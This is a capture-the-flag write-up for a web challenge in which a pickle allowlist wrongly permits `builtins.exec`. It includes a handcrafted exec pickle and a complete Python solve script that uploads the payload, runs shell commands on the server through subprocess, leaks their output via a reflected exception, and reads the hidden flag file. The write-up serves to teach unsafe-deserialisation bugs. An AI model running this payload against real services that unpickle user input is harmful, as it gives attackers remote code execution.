# Pickled Lemons

**Event:** L3m0n CTF 2026
**Category:** web
**Flag:** `L3m0n{4b030b15d6f312be4999c65e347653dc}`

---

## What you get

`app.py` (about 7 KB) and a live instance. It's a "recipe card" app: build a
lemonade recipe, export it as a `.lemoncard` file, import a friend's card to
try their mix. The blurb brags that imports are "safe" because "we built a
proper allowlist for this." Anyone who has ever seen the words *pickle* and
*import* in the same sentence should already be smiling.

::: spoiler Hint 1
Read how `find_class` is overridden. What's the one allowed name that doesn't
belong to a recipe at all?
:::

::: spoiler Hint 2
Once you have code running, don't trust the first flag-shaped file you find.
This app was clearly built by people who enjoy decoys.
:::

## First look

`/export` pickles a `Recipe` object. `/import` base64-decodes an uploaded card
and feeds it to `_CardStream`, a `pickle.Unpickler` subclass whose
`find_class` is swapped out for `_resolve_component`, which checks the
`(module, name)` pair against an allowlist before letting it through.

The allowlist itself isn't a plain Python list - it's packed with base85 +
zlib and dressed up as a "build pipeline" artifact. That's just obfuscation,
not cryptography; one `zlib.decompress(base64.b85decode(...))` later, the
real table is:

- `app.Recipe`, `app.Ingredient`
- `builtins.list`, `dict`, `str`, `int`, `float`, `bool`, `tuple`, `set`
- `builtins.exec`

::: insight
`builtins.exec` sitting on a pickle allowlist is the whole challenge. A
pickle whose `GLOBAL` opcode names `builtins.exec`, with a source string as
its `REDUCE` argument, runs that source the moment `load()` reaches it - no
`Recipe` object required. The later `isinstance(recipe, Recipe)` check never
even gets a chance to matter; by then arbitrary Python has already run.
Blocking `os.system` / `subprocess.Popen` was clearly meant to look
protective, but `exec` alone makes every one of those reachable from inside
itself.
:::

## Building the pickle

A minimal protocol-2 pickle equivalent to `builtins.exec(<source>)`:

```python
import struct
code = b"<python source>"
payload = (b"\x80\x02"
           + b"cbuiltins\nexec\n"
           + b"X" + struct.pack("<I", len(code)) + code
           + b"\x85R.")
```

Base64-encode it, POST it as the `card` file to `/import` (multipart). The
handler catches exceptions and reflects `str(e)` back into the result page,
so the trick is to make the executed code `raise Exception(stdout + stderr)`
- the error message becomes our terminal output.

As a sanity/negative control first: a pickle naming `os.system` gets rejected
outright (allowlist does its job there), confirming the filter really is
live and really is checking names - just the wrong set of names.

## Finding the real flag

Reading `/app/entrypoint.sh` through the new code-execution channel explains
the layout:

::: tabs
### Decoys
- `/app/flag.txt` -> `L3m0n{bbbb...}`, baked straight into the image.
- `/tmp/flag.txt` -> `L3m0n{cccc...}`, written at container start.
- `env` is a dead end too: the entrypoint `unset`s `FLAG` right after writing
  it out, specifically so it isn't sitting one `env` call away.

### Real
`REAL_FLAG_PATH=/tmp/data/.export_cache/bundle.dat`, a `0400` file inside a
`0700` directory - readable only because our shell runs as the same uid that
owns it.

```
cat $(grep -oP 'REAL_FLAG_PATH="\K[^"]+' /app/entrypoint.sh)
```
:::

::: pitfall
Two flag-shaped strings are a single `cat` away and neither one validates.
If your solve script stops at the first `L3m0n{...}` regex match on
`/app/flag.txt` or `/tmp/flag.txt`, you'll submit a decoy. Chase the
entrypoint logic instead of grepping blindly.
:::

::: spoiler Show the full solve script
```python
#!/usr/bin/env python3
"""Pickled Lemons (L3m0nCTF 2026, Web 500).

THE BUG
app.py subclasses pickle.Unpickler and overrides find_class with an allowlist of
(module, name) pairs. The table is base85+zlib packed "so the build pipeline can
store it", which is only obfuscation. Decoding it gives:

  app.Recipe, app.Ingredient,
  builtins.{list, dict, str, int, float, bool, tuple, set, exec}

`builtins.exec` is on the allowlist. That is straight remote code execution: a
pickle whose GLOBAL opcode names builtins.exec and whose REDUCE argument is a
code string. The `isinstance(recipe, Recipe)` check that follows is irrelevant --
the code has already run by then.

WHY THE OBVIOUS FLAG FILES ARE WRONG
The instance entrypoint (/app/entrypoint.sh) writes three flag-shaped files:

  /app/flag.txt                        L3m0n{bbbb...}   decoy, baked into the image
  /tmp/flag.txt                        L3m0n{cccc...}   decoy, planted on the RAM disk
  /tmp/data/.export_cache/bundle.dat   <the real per-team flag>

and then `unset FLAG` so `env` is not a shortcut. The real path is 0700-dir /
0400-file, but the app runs as the owning uid, so code execution reads it fine.

Usage: python3 solve.py https://<instance-host>/
"""
import base64, html, re, ssl, struct, sys
import urllib.error, urllib.request

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
BASE = sys.argv[1].rstrip("/")


def build_exec_pickle(code):
    """Protocol-2 pickle that evaluates builtins.exec(<code>)."""
    p = b"\x80\x02" + b"cbuiltins\nexec\n"
    c = code.encode()
    p += b"X" + struct.pack("<I", len(c)) + c + b"\x85R."
    return p


def run(cmd):
    """Run a shell command through the pickle channel; the exception message is
    reflected into the result page, so stdout comes back via raise Exception()."""
    code = ("import subprocess as _s\n"
            "_o = _s.run(['sh','-c',%r], capture_output=True, text=True)\n"
            "raise Exception(_o.stdout + _o.stderr)\n" % cmd)
    b64 = base64.b64encode(build_exec_pickle(code)).decode()
    boundary = "----l3m0ncard"
    body = (("--%s\r\n" % boundary).encode()
            + b'Content-Disposition: form-data; name="card"; filename="c.lemoncard"\r\n'
            + b"Content-Type: application/octet-stream\r\n\r\n" + b64.encode()
            + ("\r\n--%s--\r\n" % boundary).encode())
    r = urllib.request.Request(
        BASE + "/import", data=body,
        headers={"Content-Type": "multipart/form-data; boundary=" + boundary},
        method="POST")
    try:
        with urllib.request.urlopen(r, timeout=40, context=CTX) as resp:
            out = resp.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        out = e.read().decode(errors="replace")
    m = re.search(r'<p class="msg error">Import failed:\s*(.*?)</p>', out, re.S)
    return html.unescape(m.group(1)) if m else out


ep = run("cat /app/entrypoint.sh")
m = re.search(r'REAL_FLAG_PATH="([^"]+)"', ep)
real = m.group(1)

out = run("cat %s" % real)
m = re.search(r"L3m0n\{[0-9a-f]{32}\}", out)
print("FLAG:", m.group(0))
```
:::

## Takeaway

Never put an execution primitive on a pickle allowlist - full stop. Better
yet, don't unpickle untrusted input at all; use a data-only format (JSON) and
reconstruct objects explicitly.
